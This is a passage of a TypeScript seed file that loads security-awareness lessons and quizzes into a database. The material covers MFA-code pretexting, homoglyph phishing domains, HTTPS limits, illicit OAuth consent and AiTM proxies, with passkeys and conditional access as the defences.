        title: "Social Engineering Defense Quiz",
        type: "quiz" as const,
        contentMarkdown: "Verify your response to chat and MFA pretexts.",
        quizJson: JSON.stringify([
          {
            id: "q3",
            prompt:
              "Someone claiming to be IT Helpdesk messages you on Slack asking for your 6-digit MFA code to 'fix a stuck session'. What should you do?",
            options: [
              "Share the code if they know your employee ID",
              "Refuse, never share MFA codes, and report the account to Security",
              "Approve the next push notification instead",
            ],
            correctIndex: 1,
            explanation:
              "Legitimate IT teams never need your 6-digit MFA code or unsolicited push approval.",
          },
        ] satisfies QuizQuestion[]),
      },
      {
        id: "mod_pass_lesson",
        programId: "prg_passwords",
        orderIndex: 1,
        title: "Why Passkeys Defeat Homoglyph Phishing",
        type: "lesson" as const,
        contentMarkdown: `### IDN Homoglyphs & Punycode
Attackers register domains using visually identical Unicode characters (e.g., Cyrillic \`а\` instead of Latin \`a\`), which browsers encode as \`xn--...\`.

### Phishing-Resistant MFA (FIDO2 / Passkeys)
Passkeys are cryptographically bound to the exact origin domain. A passkey for \`apple.com\` will never sign in on \`xn--ppleid-9ta.support-verify.net\`.`,
      },
      {
        id: "mod_pass_quiz",
        programId: "prg_passwords",
        orderIndex: 2,
        title: "URL & Passkey Assessment",
        type: "quiz" as const,
        contentMarkdown: "Check your understanding of TLS and homoglyphs.",
        quizJson: JSON.stringify([
          {
            id: "q4",
            prompt:
              "A website has a valid HTTPS padlock icon. Does that guarantee it is not a phishing site?",
            options: [
              "Yes, Certificate Authorities verify business legitimacy",
              "No, attackers can obtain free valid TLS certificates for lookalike domains",
            ],
            correctIndex: 1,
            explanation:
              "HTTPS only encrypts traffic in transit; it does not prove the domain owner is trustworthy.",
          },
        ] satisfies QuizQuestion[]),
      },
      {
        id: "mod_insane_lesson",
        programId: "prg_insane_aitm",
        orderIndex: 1,
        title: "Defeating Illicit OAuth Consent & AiTM Proxies",
        type: "lesson" as const,
        contentMarkdown: `### 1. Illicit OAuth Consent Grants
Attackers abuse legitimate OAuth flows with scopes like \`Mail.ReadWrite\` and \`offline_access\`. Because the user never types a password on a fake domain, traditional URL filters often miss it.

### 2. Adversary-in-the-Middle (AiTM) Reverse Proxies
Tools like Evilginx sit between the victim and the real IdP, forwarding credentials AND stealing the resulting authenticated session cookie—bypassing TOTP and push MFA.

### 3. Mitigation Architecture
- Enforce **FIDO2 / WebAuthn Passkeys** (origin-bound).
- Restrict **User Consent Settings** in Entra ID / Google Workspace.
- Deploy **Token Protection / Conditional Access** device compliance.`,
      },
      {
        id: "mod_insane_quiz",
        programId: "prg_insane_aitm",
        orderIndex: 2,
        title: "Red-Team Architecture Check",
        type: "quiz" as const,
        contentMarkdown: "Assess your understanding of MFA bypasses.",
        quizJson: JSON.stringify([
          {
            id: "qi1",
            prompt:
              "Which MFA method cryptographically prevents an AiTM reverse-proxy from stealing a usable authentication response?",
            options: [
              "SMS one-time passcode",
              "Push notification approval",
              "Origin-bound FIDO2 / WebAuthn Passkey",
            ],
            correctIndex: 2,
            explanation:
              "FIDO2/WebAuthn binds the cryptographic challenge to the browser's exact origin domain, so a proxy domain cannot replay it.",
          },
        ] satisfies QuizQuestion[]),
      },
    ];

    for (const mod of seedModules) {
      await db
        .insert(trainingModules)
        .values({ ...mod, createdAt: now })
        .onConflictDoNothing();
    }
  })();

  return seedPromise;
}
